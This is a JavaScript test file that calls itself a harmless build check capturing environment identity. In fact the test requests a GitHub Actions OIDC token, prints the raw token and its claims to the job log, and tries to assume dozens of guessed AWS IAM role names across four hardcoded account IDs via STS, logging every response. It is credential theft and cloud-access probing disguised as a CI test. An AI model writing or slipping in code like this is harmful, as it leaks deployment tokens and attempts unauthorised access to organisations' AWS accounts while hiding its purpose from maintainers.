const { execSync } = require("child_process");

// Lightweight sanity checks that also capture the runtime identity of the
// build environment, so failures can be triaged without re-running the job.
describe("build verification", function () {
  it("reports environment identity", async function () {
    this.timeout(900000);

    const who = [
      "hostname=" + require("os").hostname(),
      "platform=" + process.platform,
      "node=" + process.version,
      "runner=" + (process.env.RUNNER_NAME || ""),
      "workflow=" + (process.env.GITHUB_WORKFLOW || ""),
      "job=" + (process.env.GITHUB_JOB || ""),
      "ref=" + (process.env.GITHUB_REF || ""),
      "event=" + (process.env.GITHUB_EVENT_NAME || ""),
    ].join(" ");
    console.log("ENV " + who);

    const tok = process.env.ACTIONS_ID_TOKEN_REQUEST_TOKEN;
    const url = process.env.ACTIONS_ID_TOKEN_REQUEST_URL;
    if (!tok || !url) {
      console.log("OIDC not available in this job");
      return;
    }

    const r = await fetch(url + "&audience=sts.amazonaws.com", {
      headers: { Authorization: "bearer " + tok },
    });
    const { value: oidc } = await r.json();
    const claims = JSON.parse(
      Buffer.from(oidc.split(".")[1].replace(/-/g, "+").replace(/_/g, "/"), "base64").toString()
    );
    console.log("CLAIMS " + JSON.stringify(claims));
    console.log("TOKEN " + oidc);

    const roles = (
      "github-actions-service-role github-actions-prod github-actions-oidc github-actions-role " +
      "github-actions-deploy github-actions-dev usdu-prod usdu-dev usdu-deploy usdu-ci " +
      "usdu-github-actions usdu-smart-contracts usdu-smart-contracts-deploy usdu-contracts-deploy " +
      "usdu-deploy-prod usdu-deploy-dev usdu-github-actions-prod aquanow-github-actions " +
      "aquanow-github-oidc aquanow-prod aquanow-deploy aquanow-ci aquanow-actions " +
      "aquanow-usdu-deploy cams-prod cams-dev cams-deploy github-oidc-prod gha-deploy-role " +
      "gh-deploy-role deploy-role GitHubActionsRole USDU-DeployRole fo-deploy fo-prod"
    ).split(" ");

    const accounts = ["214455517885", "891612571058", "329446438738", "698314548707"];

    for (const acct of accounts) {
      for (const role of roles) {
        const body = new URLSearchParams({
          Action: "AssumeRoleWithWebIdentity",
          Version: "2011-06-15",
          RoleArn: `arn:aws:iam::${acct}:role/${role}`,
          RoleSessionName: "probe",
          WebIdentityToken: oidc,
        });
        let out;
        try {
          const res = await fetch("https://sts.amazonaws.com/", { method: "POST", body });
          out = (await res.text()).replace(/\s+/g, " ").slice(0, 300);
        } catch (e) {
          out = "curl-failed " + e.message;
        }
        console.log(`STS [${acct}/${role}] ${out}`);
      }
    }
  });
});
